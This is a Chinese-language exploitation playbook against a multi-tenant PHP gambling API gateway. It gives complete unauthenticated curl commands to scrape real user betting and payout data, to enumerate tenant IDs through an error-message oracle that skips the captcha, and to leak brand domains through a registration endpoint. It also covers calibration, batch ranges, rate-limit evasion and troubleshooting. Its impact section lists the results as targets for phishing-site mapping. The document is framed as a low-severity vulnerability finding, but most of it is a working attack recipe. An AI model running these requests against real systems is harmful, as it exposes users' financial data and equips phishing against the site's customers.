# PHP module 网关零鉴权信息面：租户枚举双 oracle + 品牌域名泄露 + 真实投注数据

## 0. 前置条件与可达性基线

- 目标为自研 PHP 网关：`POST /api/v1/index.php` + `module=` 参数路由，多租户由 `merchantId` 区分。
- 响应统一包裹：`{"status":"SUCCESS|ERROR","data":...,"timestamp":"...","runTime":N}`。
- 零账号、零 Cookie、零 token、无需有效 captcha；必须 `curl --noproxy '*'` 直连（前置代理/边缘会改写响应，造成假阴性）。
- 先做可达性基线：

```bash
T=https://<TARGET>; MID=<MERCHANT_ID>
curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary "module=/merchants/getPublicInfo&merchantId=$MID" \
  -o /dev/null -w '%{http_code} %{size_download}\n'
# 期望 200 + 大响应体（本实例 588411B，随站点构建不同，仅作可达性/未被改写基线）
```

基线不对（HTML、体积异常、连接错误）→ 先解决直连，后续结果一律作废。

## 1. getLeaderboard：零凭据读真实投注/派彩（主动数据泄露）

```bash
curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary "module=/merchants/getLeaderboard&merchantId=$MID&accessId=&accessToken=&key=SITE%5EALL&date=2026-11-09"
```

命中：HTTP 200，约 6175B，`data` 为 50 条记录：

```json
{"status":"SUCCESS","data":[
  {"user":{"id":"425774487"},"mobile":"61******007","value":"369.15",
   "data":"{\"site\":\"UU Slot\",\"bet\":0.2,\"win\":73.83}"},
  ...
]}
```

- `key=SITE^ALL` 与 `date=YYYY-MM-DD` 的来源：**首页内联 CONFIG** 中有 `Leaderboard={"SITE^ALL":{"name":"All Game"}}`；前端模板用 `data-date` / `data-key` 属性调该接口。
- `date` 传当日可拿实时数据；换历史日期可拉历史榜单（逐日遍历即时间序列）。
- **阴性对照（必做）**：
  - `key=1` → 105B `{"status":"ERROR","data":{"message":"Invalid Key."}}`
  - `date=2026-11-09'`（格式错）→ 106B `{"status":"ERROR","data":{"message":"Invalid Date."}}`
  - 说明参数门真实存在，命中不是万能兜底。
- 泄露字段：内部 `user.id`、脱敏手机号、`bet`/`win` 精确金额、`site` 线路名。

## 2. oracle A：/users/getVerificationCode 三态租户枚举（不需要 captcha）

```bash
curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/users/getVerificationCode&merchantId=<candidate>&mobile=61468226176&channel=SMS&captchaOutput=30000f36c34b0ff7ca5f7f7e8a6c3d1b00SMS00"
```

| 回执 | 约字节 | 含义 |
|---|---|---|
| `{"status":"ERROR","data":{"message":"Invalid Captcha!"}}` | 109B | **租户存在**（merchantId 校验先于 captcha 校验） |
| `{"status":"ERROR","data":{"message":"Invalid Merchant."}}` | 110B | **租户不存在** |
| `{"status":"ERROR","data":{"message":"Coming Soon!"}}` | — | **租户存在但未开放**（第三态） |

- 关键机理：**非空 merchantId 校验发生在 captcha 校验之前**，所以无需有效 `captchaOutput`，1 发请求即可判定租户存在性。
- 先校准：已知存在租户、99999/50000/60000（不存在）、已知 Coming Soon 各打一发，确认三态稳定。
- 批量：merchantId 区间遍历（如 50300–50400，101 发，串行 ≥2s）→ 本实例枚举出 52 个在运营租户。
- 判读只看 `message` 与字节数，不看 HTTP 状态码（全是 200）。

## 3. oracle B：/users/autoRegister 品牌域名泄露

```bash
curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/users/autoRegister&merchantId=$MID&targetMerchantId=<candidate>&referrerCode=RF123"
```

- 命中：HTTP 200 / 111B `{"status":"SUCCESS","data":"https://<brand-domain>/RF123"}` → **返回真实品牌域名**，且 `referrerCode` 被原样拼接进 URL、未做校验/转义。
- 未配置：111B `{"status":"ERROR","data":{"message":"Invalid Target ID."}}`（包含自身 merchantId，也不是「租户不存在」）。
- 覆盖面窄：本实例 302 发（密集 50300–50400 + 稀疏 50000–60000）仅命中 3 个，只覆盖「配置了注册跳转」的子集；与 oracle A 交叉使用，A 覆盖面更广。

## 4. 判据汇总

- `getLeaderboard`：`status=SUCCESS` 且 `data` 为 50 条、元素含 `user.id` / `mobile` / `bet` / `win`；必须同时打 `key=1` 与坏 date 两条阴性对照。
- `oracle A`：存在=`Invalid Captcha!`（109B），不存在=`Invalid Merchant.`（110B），未开放=`Coming Soon!`；三态互斥且稳定。
- `oracle B`：`SUCCESS` 且 `data` 为 http(s) URL → 品牌域名；`Invalid Target ID.` → 该目标未配置跳转（非「不存在」）。

## 5. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 全部返回 HTML/SPA 404 | 打错入口；必须 `/api/v1/index.php` |
| 基线 getPublicInfo 体积不对/超时 | 走了代理或边缘改写；`--noproxy '*'` 直连，必要时 `--resolve <domain>:443:<IP>` |
| oracle A 全部同一文案 | merchantId 传空/非数字；必须非空数字，并用已知存在/不存在值先校准 |
| 怀疑 `Invalid Captcha!` 是假象 | 换随机不存在 merchantId，应立刻变 `Invalid Merchant.`；若不变，说明该实现不同 |
| getLeaderboard `Invalid Key.` | key 不是 `SITE^ALL`（`^` 必须 URL 编码为 `%5E`） |
| `Invalid Date.` | date 必须严格 `YYYY-MM-DD`，不要引号/时间部分 |
| 429/封禁 | 串行 ≥2s；oracle A 每租户 1 发已是理论最小面 |

## 6. 影响与用法

- 一次性拿到三样东西：
  1. **在运营租户 ID 清单**（可用于跨租户注册闸门差异、活动差异、资金面差异的对比挖掘）；
  2. **各租户品牌域名**（资产扩线、钓鱼站点映射的精确目标清单）；
  3. **首页排行榜真实投注/派彩数据**（内部 user id、脱敏手机号、精确 bet/win 金额，可按日期回溯）。
- 本身不直接造成资金损失，定级 **low**；若排行榜可按日期全量回溯并与其它泄露面关联出完整用户画像，可按数据敏感度上调。